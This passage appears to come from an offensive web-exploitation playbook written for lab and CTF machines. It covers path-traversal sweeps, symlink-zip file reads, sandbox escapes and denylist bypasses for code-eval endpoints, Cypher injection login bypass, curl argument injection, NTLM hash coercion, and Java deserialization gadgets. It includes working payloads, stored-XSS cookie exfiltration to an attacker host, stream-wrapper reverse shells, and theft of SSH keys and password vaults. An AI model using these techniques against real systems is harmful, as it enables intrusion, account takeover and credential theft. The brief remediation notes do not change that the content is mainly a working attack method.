  (a rendered-markdown share link, etc.) that a cron deletes after ~a minute, the
  link can already be dead when the bot visits ("invalid file", no XSS).
  Upload-and-deliver in a tight loop so a fresh copy is always present when the
  bot next polls, rather than delivering once and waiting.

## An upload that EXTRACTS an archive server-side — read the destination before reaching for a shell

An upload that takes an *archive* (accepts several of zip/7z/rar and says
"extracted") and unpacks it server-side is a different animal from a plain file
upload. Enumerate the destination first — it tells you which class of bug is
intended:

- **Where do the extracted files land, and is that path web-servable?** Upload a
  uniquely-named file, then request it. If the extract dir returns 403 for *both*
  a real file and a nonexistent one, it is a config-level `Require all denied` — a
  webshell there can never execute, and that denial is a deliberate signpost that
  the intended primitive acts *outside* that folder.
- **Is traversal actually possible?** Test `../`, Windows `..\`, and absolute
  (`C:\...`) entry names across *every* accepted format and several depths. If all
  are sanitised identically, the app uses one robust extractor (modern `ZipArchive`/
  `7z` sanitise); stop hand-crafting traversal archives and re-read the design.
- **The tell for NTLM coercion (Windows):** extract-to-a-web-inaccessible-folder
  **+** a "someone reviews the upload" workflow (careers/resume/report portals) =
  the file is meant to be opened in the *filesystem*, not served. Put a UNC-
  referencing auto-trigger in the archive — a `.library-ms`
  (`<simpleLocation><url>\\you\share</url>`), `.lnk`/`.url` with a UNC icon, `.scf`,
  or `desktop.ini` — start Responder, and catch the reviewer/indexer's Net-NTLMv2.
  The `.library-ms` variant fires on mere folder processing and needs the *full*
  library XML, not a stub. Rank this **above** webshell/traversal the moment the
  extract dir is web-denied. If the callback never lands, first confirm the box can
  reach you at all (a prior capture from any host proves the VPN path) before
  assuming your trigger is wrong — a dormant review task is a machine-state issue,
  not an exploit bug.

## An upload that stores an archived SYMLINK — arbitrary file read, not RCE

A different archive-upload class: the app unpacks your archive and later *serves*
or *reads back* the extracted entries (an image library, an import that becomes
content). If it preserves symlinks, pack a symlink pointing at an absolute host
path and then request the stored entry — the response is the link's **target**.
This is a read primitive (as the app user), the delivery is self-contained (no
callback — promote it when egress is blocked), and it chains straight into config
files holding downstream creds.

The method, version-agnostic:

1. Pin the product/version; check whether its archive/import path follows
   symlinks (CVEs of this exact shape exist across CMSes — e.g. Ghost < 5.59.1,
   CVE-2023-40028, via the admin content-import `db` endpoint).
2. **Your zip library probably dereferences symlinks when adding files** — the
   single most common reason a public PoC "uploads a symlink" but reads nothing.
   In Python, do *not* `zipf.write(symlinkpath)`; synthesise the entry so it *is*
   a symlink: `zi = ZipInfo('dir/name'); zi.external_attr = 0o120777 << 16` (the
   `S_IFLNK` mode bits) and `z.writestr(zi, '/etc/passwd')` — the body is the
   target path. Verify with `unzip -l`/`zipinfo` that the entry shows as `l…`.
3. Upload, then fetch the stored entry's served URL; iterate targets
   (`/etc/passwd` to confirm, then the app's own `config.*`/secrets).

Validate the primitive on a known file before trusting an empty read as "patched".

## After exploitation

Whatever the vector, aim for a reverse shell (see `references/foothold.md`) or
a credential. A web shell is fine as a stepping stone but upgrade quickly —
interactive access is where enumeration gets fast.

## Sanitiser that runs once

A path filter implemented as a substitution rather than a resolution is bypassed by a payload that
*reconstructs* the forbidden sequence after one pass:

```php
$file = str_replace("../", "", $_GET['f']);   // single pass
```

`....//` → the filter removes the inner `../` → `../` survives. Same shape for `..././`,
`....\\` on Windows, and for `str_replace` chains that strip `..%2f`. The tell is that the
endpoint returns a *file-not-found* style error rather than a validation error: it means your input
reached a filesystem call.

**Sweep the depth, do not test one depth.** The number of `../` needed is the depth of the
application's base directory, which you do not know. One probe at the wrong depth returns exactly
the same "not found" as a working filter, and reads as a dead end:

```bash
for n in $(seq 1 8); do
  p=$(printf '....//%.0s' $(seq 1 $n))
  curl -s --path-as-is "$URL?f=${p}etc/passwd" | head -c 40; echo "  <- depth $n"
done
```

Do this for every traversal form you try (`../`, `....//`, `..%2f`, `%2e%2e%2f`, `..%252f`) before
recording the parameter as DEAD — and prefer `--path-as-is`, since curl collapses `..` itself.

**Discipline for any blind probing sweep** (path brute force, a writability/existence oracle, a
traversal fuzz) — the sweep's own defects fake negative results:

- **Distinguish "no" from "no answer".** If the oracle rides a service that can time out, a timeout
  is not a negative — read the app's own error text (a distinct "timed out" vs "not found"/"failed"
  message is the discriminator) and retry the timeouts, or a slow response reads as "the file isn't
  there" and you miss it.
- **Don't over-parallelise against a small worker pool.** A handful of concurrent sweepers can
  saturate a gunicorn/puma app, turn every probe into a timeout (poisoning the point above) and
  degrade the box for everyone. Measure one request's cost first, then pick concurrency; ~1 rps is
  usually plenty.
- **When brute force fails, question the *shape* of the candidates before adding more words.** A
  generator that only emits `<root>/<word>` and `<root>/<word>/files` can never produce a
  three-component layout like `<vhost>/public/files`. If no wordlist hits, the path template — not
  the wordlist — may be what is wrong.

Once a read lands, read the *deployment* before anything else: the web-server vhost config (it names
the document root), the systemd unit (it names the service user and every `ReadWritePaths=` grant),
and the application source. A blind file-write primitive elsewhere in the estate becomes a targeted
one the moment you know which single directory the service is permitted to write into.

## A sanitiser applied to N-1 fields — audit the call sites, not the import

An application that imports DOMPurify, uses `escape()`, or calls a `sanitize()` helper is not
"an application that sanitises". It is an application with a sanitiser, and the question is how
many of its sinks actually call it. The recurring shape on modern SPAs is a template literal
assembled into `innerHTML` where every field is wrapped except one:

```js
<p>Report ID: ${DOMPurify.sanitize(report.id)}</p>
<h3>Name: ${DOMPurify.sanitize(report.name)}</h3>
<div>
    ${report.details}          <!-- the free-text body -->
</div>
```

The omitted field is nearly always the **longest free-text one** — a body, a description, a
comment, a note — because the short identifier fields get written first and carefully, and the
prose field gets added later by someone who is looking at working, apparently-safe code.

How to audit it in one pass, before any payload:

```bash
# every interpolation into innerHTML, with its neighbours, so gaps are visible
grep -nE 'innerHTML|insertAdjacentHTML|\$\{[a-zA-Z_.]+\}' index.html
# then: for each render loop, count sanitise calls vs interpolated fields
```

If the counts differ, the difference is the sink. This beats blind XSS payloads because it tells you
*which field*, and therefore which endpoint writes it, before you send anything.

Three multipliers to check the moment a stored-XSS sink is found — together they turn a
self-XSS-shaped bug into full account takeover, and each is a separate grep:

- **A privileged viewer on a schedule.** A submission endpoint whose success message mentions
  review, moderation, approval or an admin queue is telling you a bot opens the rendered page.
  Confirm with a callback before writing a real payload; a headless-Chrome reviewer usually fires
  within a minute.
- **Session cookie readable by JS.** `SESSION_COOKIE_HTTPONLY = False` (Flask),
  `httpOnly: false` (express-session), or the flag simply absent. Exfiltrating `document.cookie`
  is then the whole attack — no need to drive the admin UI through the XSS.
- **Registration open.** If anyone can create the account that submits the report, the bug is
  reachable unauthenticated in practice.

Note the direction of the escalation: the stored XSS is rarely the prize. It buys an admin session,
and the admin session buys whatever *admin-only* endpoint is the real primitive (an export, a log
reader, a user-impersonation route). Enumerate the admin API from the client's own JS as soon as the
session lands, and rank those routes by how file-shaped their parameters are.

## User input written into a server-side script that is later executed

A whole class of app RCE: the server stores request-controlled input into a file it
*re-parses or executes* on a later request — a Lua/PHP session file, a config it
`include`s/`dofile`s, a rate-limiter counter, a template. If you can break out of the
string context the value is stored in, you inject code that runs with the app's
privileges on the next request. Look for it whenever a value you supply reappears in
a stored server-side artifact.

Two things make it exploitable and are worth probing directly:

- **A validation-vs-sink desync, classically via a NUL byte.** The check that
  approves your request truncates the input (C-string semantics) while the code that
  *stores* it uses the full bytes. So `anonymous\x00<payload>` passes an
  "is this an allowed user?" check as `anonymous`, but the whole string — payload
  included — lands in the session/state file. *(Wing FTP ≤7.4.4, CVE-2025-47812: the
  username after a `%00` breaks out of a Lua `[[ ]]` long-string with `]]`, injects
  `io.popen(...)`, and executes when the `UID`-cookie'd session is next loaded via
  `/dir.html`.)*
- **A synchronous execution oracle beats a reverse shell here.** If the injected
  language can read command output (`io.popen`/`os.capture`, PHP `shell_exec` echoed
  into the response), pull output back in the HTTP response instead of catching a
  shell — no listener, survives egress filtering, and is far easier to script. When
  you inject a raw command, base64-wrap it and URL-encode the inner string: a bare
  `&` splits the POST body and base64's own `+` decodes to a space.

Pin the product version (a login-page footer, `Server:` header, a `/version`
endpoint) and hunt the CVE + PoC for the *mechanism* before hand-rolling. Keep the
per-product payload in `local.md`; the transferable rule is **"stored input that is
later executed + a check/sink desync = RCE."**

## An in-process interpreter fed submitted code is RCE — a "sandbox" is a version to look up, not a boundary

Distinct from the stored-then-executed class above: here the endpoint hands your
input *straight* to a language interpreter embedded in the app process
(`js2py.eval_js`, `vm2`/`vm`, `PyExecJS`, Lua `load`, `expr`/`asteval`, a
"formula"/"rule" field, an unpickle). The author usually calls a `disable_*` /
`safe_mode` toggle and believes it is sandboxed. Treat that toggle as decoration:

1. **Find the sink and its auth.** Grep the source (often downloadable — see the
   `/download` habit) for `eval`, `exec`, `Function(`, `vm.run`, `pickle.loads`,
   `render_template_string`. Check the route's session guard *independently* of
   the app's other routes — the eval endpoint is frequently the one left
   unauthenticated. *(CodePartTwo: `/run_code` had no `session` check while every
   data route did.)*
2. **Pin the interpreter version and hunt its escape CVE.** An in-process
   sandbox is only as good as the library; nearly all have a public escape.
   Search `"<lib> <version> sandbox escape"` + GitHub PoC and read it for the
   *mechanism* (which object traversal reaches the dangerous class). The escape
   is what makes the "disabled" import toggle irrelevant — it never imports
   anything, it walks the object graph already in memory. *(js2py 0.74 →
   CVE-2024-28397: `{}`→`__class__`→`__base__`→`__subclasses__()` to
   `subprocess.Popen`, bypassing `disable_pyimport()`; vm2 has its own line of
   escapes; Python `pickle`/`yaml.load` need no escape at all.)*
3. **Return output in-band; do not reach for a shell first.** These sinks give a
   synchronous result channel — the eval's own return value. Run the command with
   `Popen(...).communicate()` and return stdout as the expression value; no
   listener, survives egress filtering. One host-language gotcha: a value that is
   host `bytes` may not coerce to the guest string type — decode it host-side
   inside the payload before returning. *(js2py: `out[0].decode("utf-8")`, else
   `Cannot convert object to primitive value`.)*

Keep the per-library escape payload in `local.md`; the transferable rule is
**"an interpreter embedded in the app process is not a sandbox — pin its version,
find the published escape, and the return value is your output oracle."**

**The hand-rolled variant: a denylist over the submitted *source text*.** When the
app has no sandbox library at all but filters the code string before `exec()` —
`for kw in [...]: if kw in code.lower(): reject` — you need no CVE, only to emit a
payload in which none of the banned tokens appears *as source*. Two moves compose:
(1) build every sensitive string at runtime so the literal never shows up —
`chr(111)+chr(115)` is `"os"` at runtime but the source has no `os`; implicit
concatenation (`'o' 's'`) works only if the join itself spells nothing banned, so
`chr()` is the safe default. (2) Reach `os`/builtins through the pure-stdlib object
graph rather than `import`: `().__class__.__base__.__subclasses__()`, find
`catch_warnings`, then `cw.__init__.__globals__[BI][IMP]('os')` where `BI`/`IMP`
are the `chr()`-built strings `"__builtins__"`/`"__import__"`. Then
`os.popen(cmd).read()` returns output in the same response. First *map the filter*
empirically (submit `print("X")#<word>` per candidate — a block vs an `X` tells you
each banned substring) so your payload is minimal and you learn whether the check is
substring or word-bounded. The denylist is the vuln; name process isolation as the
fix. *(code.htb: unauth `/run_code`, substring denylist incl. `__builtins__`.)*

## An arbitrary-file-read runs as the app user — read the app user's own secrets

When a web bug gives file read (LFI, path traversal, an S3/uploader traversal like
CamaleonCMS CVE-2026-1776's `download_private_file?file=..`), remember the read
executes with the **web process's identity**. Two high-value moves before anything exotic:

- **Find who that is:** read `/etc/systemd/system/<app>.service` (or the nginx/puma
  config) for `User=` and `WorkingDirectory=`. `/proc/self/cwd/...` reaches the app
  root even when you don't know the absolute path. (Note: procfs *content* like
  `/proc/self/environ|status` often reads back empty through an uploader-style read
  that stats size first — files reporting size 0 return nothing.)
- **If the app runs as a real login user, a READ bug is a shell.** Read that user's
  own `~/.ssh/id_*` (0600 is fine — you *are* them), crack the passphrase
  (`ssh2john`+rockyou) and SSH in. No RCE required. If it runs as `www-data`/a
  service account, pivot instead to `config/master.key` (+`credentials.yml.enc` →
  `secret_key_base`), `database.yml`, the app DB, and world-readable flags.
- **Enumerate the *target user's* app-data dirs, not just dotfiles.** A read bug
  as the web user can still reach a human user's home if the home is traversable
  (`o+x`) and the file is world-readable. The highest-yield spot is not
  `~/.bashrc` but the per-application data stores under `~/.local/share/<app>/` and
  `~/.config/<app>/` — where CLI tools and password managers keep their vaults
  (e.g. a Python `cryptocode`-based manager stores an encrypted blob there). Learn
  the exact storage path from the *tool's* docs (researching a product is allowed);
  a dotfile wordlist will miss it. Such vaults are usually offline-crackable: feed
  a wordlist to the tool's own `decrypt()`, which returns false/empty on a wrong
  key — a clean oracle, and the master password is often in `rockyou`. The flag
  itself may also sit in a web-user-readable path under a randomised name (e.g.
  `/var/www/html/user_<rand>.txt`), invisible to `find -name user.txt` but trivial
  to read once named.

Framework note: a Rails `_*_session` cookie that decrypts (with a leaked
`secret_key_base`) to no user id means auth lives elsewhere — e.g. CamaleonCMS's
plain `auth_token` cookie bound to client IP (`<db-auth_token>&M&<ip>`), replayable
straight from the DB you just read. It authenticates GETs, but Rails CSRF still
blocks POST/DELETE without a full session.

## A CMS's own deny rules and features leak what you need (Grav class)

Flat-file CMSs guard their internals with web-server rules and helpful admin
tools; both leak. Three transferable moves, with Grav as the worked example:

- **The stock deny config is an unauthenticated file-existence oracle.** Grav's
  `.htaccess` only routes *non-existent* paths into `index.php`
  (`RewriteCond %{REQUEST_FILENAME} !-f`), then blanket-denies real files under
  `bin|cache|logs|backup|user/*.yaml|…`. So **403 (server error page) = the file
  exists**, **404 (the CMS's themed 404) = it does not** — distinguish by size,
  not code alone. Fuzz `user/accounts/FUZZ.yaml` to enumerate accounts and
  `user/plugins/*/blueprints.yaml` to list plugins, with no credential. Any CMS
  whose "denied" and "missing" responses differ has this oracle.
- **A backup/export tool is an arbitrary *read*, and often a token exfil.** A
  low-privileged admin who can only reach "Backups" can still trigger a full-site
  archive whose default root includes `user/accounts/*.yaml` — every password
  hash **and** the plaintext password-reset token field. Then abuse the reset
  flow as a loop: POST forgot-password (writes a fresh `reset:` token into the
  account YAML) → run a backup → read the token → POST reset → set the password.
  Account takeover of a *higher*-privileged CMS user without cracking a hash.
  Generalises to any export feature that bundles credential/token stores.
- **Pin the exact version and treat "undefined function" leniency as RCE.** Grav
  ≤1.7.4x with `system.twig.undefined_functions: true` maps unknown Twig
  functions to PHP functions through an *incomplete* denylist
  (`Utils::isDangerousFunction` omits the `file_*`/`scandir` family), so a page
  authored by any Pages-capable account with `process.twig` on runs
  `read_file()`, `scandir()`, `base64_decode()` as the web user — arbitrary read
  and a stepping stone to exec. Version-pin a headerless CMS by md5-bisecting its
  served static assets (bundled jQuery, admin theme CSS/JS) against upstream git
  tags. Keep the box-specific payload in `local.md`; the method — deny-rule
  oracle, export-as-read, undefined-function SSTI — is the reusable part.

**A canonicalisation check wired to the wrong operation is no guard.** Code like
`if (path.normalize(p) == p) { … }` reads as a traversal guard, but check *which*
operation it gates. A `..` path makes the equality **false**, so if the dangerous
read/write sits **outside** that `if` (or in its `else`), the check only ever
protected the safe branch. Seen in a Node file store: `normalize==` gated a
*remote* fetch while the local `readFile(base+name)` ran unconditionally → full
arbitrary read via `/file/..%2f..%2f…` (URL-encoded slashes smuggle a traversal
through a single-segment `:param`). The fix — and what to confirm is present — is
comparing a *resolved* path (`fs.realpath`) against an allow-listed prefix
**before any fs call**, not the raw string against its own normalisation.

## "Encrypted" storage that is really XOR

When an app claims to encrypt stored files, compare lengths first:
**|ciphertext| == |plaintext| means a stream/XOR cipher, not a block cipher** (no
padding, no IV expansion). Upload a known plaintext, fetch the raw stored blob
(often reachable via a `static`/`public` mount the app forgot maps to the upload
dir), and XOR the two — the result *is* the keystream. If it repeats with period
N, the key is those N bytes and you can decrypt every stored file. Better: if a
read endpoint decrypts on the way out, it will happily XOR-*decode* any file a
traversal feeds it, so you recover **plaintext source** by XORing the response
back with the recovered key (the download link often hands you clean base64 of
the decoded bytes). Static repeating-key XOR sold as "military grade" is a
recurring lab joke; treat any equal-length "ciphertext" as a one-known-plaintext
break.

## Services that execute attacker-supplied browser code

A feature that accepts a browser extension, a userscript, a "render this page for
me" job or any headless-browser automation and runs it server-side hands you a
**full HTTP client inside the target's network namespace**. Treat it as SSRF with
the strongest possible primitive set, and work it in this order.

**1. Build the return channel before writing any payload.** Upload something
inert whose only job is to prove what comes back. If the launcher passes
`--enable-logging=stderr --v=1` (or the app tails the browser's stderr) and hands
that log to the submitter, then `console.log()` is a synchronous exfil channel and
the SSRF is not blind — you can read whole response bodies. If nothing comes back,
fall back to an out-of-band callback and treat the SSRF as blind.

**2. Read the log for the URLs the automation itself visits.** Those are the
internal hostnames and vhosts nothing on the public site links to, and they are
free — no wordlist finds an unlinked `Host:`-gated vhost faster than watching the
bot navigate to it.

**3. Then reach inward.** A Chrome MV3 extension declaring
`"host_permissions": ["<all_urls>"]` `fetch()`es cross-origin from its service
worker with no CORS involvement, so a service bound to `127.0.0.1` is reachable —
loopback binding is a control against the network, not against a browser running
on the host. Enumerate the loopback ports (a `TypeError: Failed to fetch` vs a
status code is a clean open/closed oracle), and dump
`chrome.cookies.getAll({})` with the `cookies` permission, which returns HttpOnly
cookies the page's own JS cannot see. A throwaway profile makes cookie theft
worthless; check whether the automation logs in before investing in it.

**Delivery traps.** PHP uploaders commonly test `$_FILES[..]['type']`, which is
the *client-declared* MIME — set it explicitly (`curl -F
"f=@x.zip;type=application/zip"`) rather than concluding the filter is content
based. Output parked in `$_SESSION` needs a cookie jar across the POST and the
polling GET. And a `--load-extension` run does **not** grant "Allow access to file
URLs", so `fetch('file:///…')` from the extension is a dead end — go through an
internal HTTP service instead.

**Reporting angle.** The fix is never "validate the uploaded extension". It is to
give the sandbox no route to loopback or RFC1918, and to stop returning the
browser's verbose log to the submitter.

## A user-controlled PHP stream wrapper in `fopen`/`file_get_contents` is RCE, not just file read

Any sink of the shape `fopen($userinput . $path, ...)` / `file_get_contents($userinput.$path)`
/ `include`/`readfile` where part of the argument is attacker-chosen is a
**stream-wrapper injection**, and PHP's wrappers go well past file read:

- `php://filter/...` — read source (base64) *if the result is echoed*. Useless
  when the sink only `echo`es the resource handle (`Resource id #N`) rather than
  the content — recognise that and pivot to a side-effecting wrapper.
- `ssh2.exec://user:pass@host:port/command` — **command execution** on `host`
  (usually `127.0.0.1`) as that SSH user, purely as a side effect of opening the
  stream. Needs the `ssh2` PHP extension; confirm it (and egress) in one probe by
  pointing `ssh2.exec://a:b@<you>:<port>/x` at your own listener — a
  `SSH-2.0-libssh2_* PHP` banner hitting your socket proves both at once.
- `expect://command`, `phar://evil.phar/x` (metadata unserialize → POP chain),
  `data://`, `http(s)://` (SSRF) are the other members of the class.

Method: when you find such a sink, (1) list which wrappers the build supports by
probing, (2) if the sink is blind (echoes only a handle) choose a wrapper whose
effect is observable out of band — `ssh2.exec` with a reverse shell / an
HTTP `curl`-back, not `php://filter`. Two delivery traps: the app often
**appends a fixed suffix** (e.g. the looked-up file path) to your wrapper string,
so terminate the command with `;#` to comment the trailing bytes; and for
`ssh2.exec` you need a real local credential (crack a leaked hash, reuse an app
password) because there is no externally-exposed SSH. A credential is often
reachable before this sink is (leaked DB, config, backup) — read first.
Remediation to cite: never pass request input as a stream wrapper; allow-list
concrete safe formats; disable unused wrappers.

## Reset/recovery endpoints that take a username and no proof-of-ownership = account takeover

A "reset security answers / password" handler that runs
`UPDATE users SET answer1..3 WHERE user_name = ?` (or sets a reset token) using an
**attacker-supplied username** with no check that it is the session user — paired
with a recovery login that trusts those answers — is a one-request takeover of any
account, including the admin. Test it with two throwaway accounts (set A's
recovery material from B's session, then log in as A). Always check the recovery
path, not just the primary login: the primary login is usually sound and the
recovery flow is where the missing authorization lives.

## A named-CVE narrative that refuses to fire is a decoy — probe what the endpoint actually does

When an app loudly advertises the surface for one specific CVE (a `/cgi-bin/php-cgi`
"PHP-CGI Handler" with a "we kept the Windows php-cgi.exe handling" note = an
engraved invitation to CVE-2024-4577/2012-1823) and the canonical exploit will not
trigger — the arg-injection gives a canned/constant response, no best-fit byte
(sweep 0x80–0xFF for the one that maps to `-`) changes behaviour, every wrapper
(`php://input`, `data://`, a file path) returns the same marker — treat the CVE as
**bait**. A WAF that returns a fixed string only when it sees `php://input` is
detection theatre, not a vuln. Stop iterating the CVE and characterise the real
handler: vary the POST body and watch what comes back.

The discriminator between reflection, `eval`, and shell is three payloads:

```
echo 1+1;      -> "2"            = eval (compute)
echo 1+1;      -> "1+1"          = reflection (literal) OR shell echo
echo `id`;     -> "uid=0(root)"  = the body is run in a SHELL (backticks execute)
echo chr(65);  -> "A" vs "chr(65)"  = eval vs reflection
```

`echo \`id\`` returning command output means the endpoint pipes your input through
a shell — often as root in a "diagnostic" pod. That is a plain command injection
wearing a CVE costume, and it beats the CVE you were sent to chase.

## WordPress POST payloads with NUL bytes get mangled by wp_magic_quotes

A PHP-object-injection payload for a WP plugin (GiveWP CVE-2024-5932 and kin) that
needs real `\x00` bytes for protected-property names (`s:10:"\0*\0_values"`)
frequently *fails hand-rolled* even though the serialization is byte-correct: WP's
`wp_magic_quotes()` addslashes-es `$_POST` and the plugin may `unserialize()`
before `wp_unslash()`, so your declared string lengths no longer match. A clean 302
to the normal success page with no execution is the symptom. Rather than reverse
the exact slashing, deliver via the published exploit's own encoding (the bypass
variant — e.g. CVE-2024-8353 for GiveWP — or the Metasploit module handles it) and
use it only to drop a webshell; then work from the shell.

## Cypher / Neo4j injection — error reflection + UNION auth bypass

A graph app whose login or search concatenates input into a Cypher query. A
single quote in the field returns `Neo.ClientError.Statement.SyntaxError` — and
these apps routinely reflect the **whole query** in the error, handing you the
exact structure for free. The common login shape:

```
MATCH (u:USER)-[:SECRET]->(h:SHA1) WHERE u.name = '<username>' return h.value as hash
```

i.e. it fetches the stored password hash and the app compares `SHA1(password)`
to it. You do not need anyone's real hash — make the query **return a hash of a
password you choose**. The gotcha: a bare `RETURN` gated by a `MATCH` that
matches nothing yields zero rows, so inject a `UNION` whose second part is a
*MATCH-less* `RETURN` (always one row), and comment out the trailing clause:

```
username = x' RETURN h.value as hash UNION RETURN '<sha1(test)>' as hash //
password = test
```

→ valid session (here a JWT `access-token` cookie) for an account you can't
authenticate to normally. Then hunt for an authenticated **raw query endpoint**
(`/api/cypher?query=`): these apps expose one for the graph view, and it runs
arbitrary Cypher → enumerate custom procedures and pivot to RCE (see the Neo4j
section in `services.md`). Fixes the app ignored: parameterised queries
(`$username`) and not reflecting DB errors. Column names must match across a
`UNION`; `//` is a Cypher line comment.

## A "URL checker"/SSRF that shells out to `curl` is argument injection, not just SSRF

When a feature fetches a user-supplied URL and the backend builds a *shell* command
(`exec("/usr/bin/curl -s $url")`, `system("wget $url")`, …), look for **argument
injection** before assuming plain SSRF. The tell:

- Fingerprint the fetcher (its `User-Agent` on your listener = `curl/x`, `Wget/x`).
- A space in your input splits into extra argv **but** shell metacharacters
  (`; | & $ \` ( )`) are passed literally → the backend used `escapeshellcmd()`,
  which escapes metacharacters **but not whitespace**. No shell injection, but full
  control of the tool's flags.

A scheme allow-list implemented as a *prefix* check
(`preg_match('|^https?://|', $url)`) only validates the start of the string, so you
inject a **second URL argument with any scheme**:

```
url=http://127.0.0.1/ file:///etc/passwd      # curl fetches both; app reflects the file → arbitrary read
url=http://127.0.0.1/ -o /tmp/x <your-url>    # -o writes the fetched body anywhere the web user can write
```

For `curl` specifically: `file://` = arbitrary file read (as the web user); `-o`/`-O`
= arbitrary file *write* (webshell only if a served dir is web-user-writable — often
the webroot is root-owned, so this is read-primary); `-H`/`-A`/`-x` manipulate the
outbound request; `-K <file>` reads options from a file you planted. `curl` cannot
list directories over `file://`, so you must know filenames — enumerate via read of
`/etc/passwd`, configs, and the app source, and see the file-read→app-data note in
`privesc-linux.md`. Egress to the VPN often still works even when *public* fetches
fail ("down"): confirm by pointing the fetch at your own listener before ruling out
reverse shells.

## Client-side crypto / in-browser "AI processing" is not a trust boundary
When an app does work in the browser — encrypts a payload, runs Whisper/an
OCR/a summariser — and the server stores or trusts the result, read the client
code for the key or the submit call and **replay it yourself**. A symmetric key
shipped in JS (`const ENCRYPTION_KEY = '…'`) lets an anonymous attacker produce
ciphertext the server will accept as genuine: the encryption authenticates
nothing. Reproduce the browser's exact request (same `action`, nonce, encrypted
blob) and you write arbitrary "transcription"/"summary"/"analysis" content. Pair
this with the sink question below. *(A logged-out WordPress `wp_create_nonce` is
stable and `nopriv` AJAX actions accept the nonce printed in the page.)*

## For every stored value, find the sink and whether it is escaped
A custom field (post meta, a "submission", a review note) that is written by one
role and rendered to another is a stored-XSS candidate. Grep the server source
for where it is echoed: `nl2br($x)`, `echo $x`, `innerHTML` without
`esc_html`/`htmlspecialchars` is the bug. The data often is **not** in any
public API (REST shows the post but not the meta) precisely because it renders
only in an admin screen — which means the viewer is privileged. A code comment
describing "symbol mapping for injection", a field that accepts HTML, or a
"review"/"moderation" queue all point at an automated privileged viewer.

## Stored XSS against an admin: prefer a same-origin privileged action to a callback
When egress to your box is unknown (filtered ports, a headless reviewer bot),
do not build the payload around exfiltrating a cookie. Make it act *as* the admin
in-origin: fetch `/wp-admin/user-new.php`, scrape `_wpnonce_create-user`, POST a
new `administrator`; or hit the plugin/theme editor/uploader for direct PHP RCE.
An `<img src=x onerror=…>` fires regardless of how the HTML was inserted, unlike
an injected `<script>`. The result (new creds, a planted file) is something you
then reach directly — no inbound connection required. See the egress-direction
rule in the skill's enumeration section.

Three failure modes that read as "the XSS didn't work" when it did:
- **CSP splits your read channel from your exfil channel.** A `connect-src 'self'`
  policy lets `fetch()` read *same-origin* pages fine but silently blocks `fetch`
  to your collector — and the rejection is a generic `TypeError: NetworkError`
  that looks identical to a dead payload. `img-src` is almost always looser, so
  exfiltrate with `new Image().src='http://you/?b='+encodeURIComponent(x)`, never
  a `fetch` to your box. Read with `fetch` (same-origin), send with `<img>`.
- **A review/preview bot visits each resource once and may delete it afterwards.**
  Re-pointing the *same* repo/ticket/URL at a new payload gets silently skipped
  (already reviewed, or gone). Create a **fresh resource per iteration** — a new
  repo name each time — or you'll conclude the technique failed when the bot just
  deduped. Confirm the bot ran at all with a no-op beacon (`/?t=start`) at the top
  of the payload.
- **The bot often runs off-host:** it can reach *your* VPN IP but not the app's
  `127.0.0.1:<port>`, so build the payload around the page's *own* origin
  (relative/same-origin fetches), not `localhost`. A privileged reviewer session
  (e.g. a Gitea **admin** bot on a 1.22.0 `javascript:`-description XSS,
  CVE-2024-6886) then reads private repos/pages *for* you — the win is the data
  it returns, not its cookie (which is usually `HttpOnly`).

## SQLi in a field the parser stores but never reflects

A parser/validator that strictly checks every field you can *see* in the
response can still have an injectable field it only *persists*. The tell: the app
rejects malformed input everywhere and reflects just one or two sanitised values,
so nothing looks injectable — but each request is logged/audited to a table, and
that write is built by string concatenation. The vulnerable field is typically a
free-text / "notes" / "comment" / "individual use" field with no business
meaning and the loosest validation. Method: put a single quote (and a `)` /
comment) into **every** stored field, not only reflected ones, and watch for a
reflected DB error, a `500`, or a timing change — a blind sink confirmed by a
leaked error is still fully exploitable (error-based extraction, stacked queries
on PostgreSQL/MySQL-multi). Don't conclude "validated" from the happy-path
response alone. Fix to cite: parameterise the audit/log write.

## Java deserialization: "the sink fires but nothing executes" triage

When a confirmed deserialization sink (native `readObject`) appears to do nothing, separate the
three independent failure causes before abandoning it — each needs a different fix:

1. **Transport/encoding.** A framework parameter is often not plain base64. Call the application's
   *own* encoder to produce the value (e.g. OpenAM/Jato `jato.clientSession` is HTTP64 =
   deflate + URL-safe base64 via `com.iplanet.jato.util.Encoder.encodeHttp64`; call it from the
   shipped jar). Plain base64 is accepted and silently discarded.
2. **Gadget availability.** Read the *server-side exception* to classify each gadget:
   library self-hardening (`UnsupportedOperationException` "serialization ... disabled" — CC 3.2.2
   functors, groovy 2.4.x `MethodClosure`), class absent (`ClassNotFoundException`), class present
   but wrong version (`InvalidClassException: local class incompatible` serialVersionUID — fix by
   prepending the target's exact lib jar to ysoserial's classpath so it shadows the bundled copy),
   or a name-based filter (`InvalidClassException: filter status: REJECTED`). A hardened library is
   the library refusing, not a filter — enumerate the *whole* classpath for an un-hardened gadget
   source (Apache Click, C3P0, etc.) rather than grinding the neutered ones.
3. **JVM reflection policy (Java 17+).** Gadgets that reflect into JDK-internal classes
   (`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`) are blocked on Java 16+ even
   when the gadget chain is valid. Rebuild the TemplatesImpl gadget around **Xalan's own**
   `org.apache.xalan.xsltc.trax.TemplatesImpl` (an ordinary classpath class when xalan is bundled)
   — reflection on it is permitted, so the same Click/Beanutils-style chain works on any JVM.

Confirm the sink actually fires **egress-independently of command execution** with a `JRMPClient`
gadget (it opens an outbound RMI connection on deserialization regardless of any gadget library or
JVM policy) and watch for the callback. A `sleep N` timing oracle is unreliable for exec-based
gadgets because `Runtime.exec` is non-blocking and never delays the response.
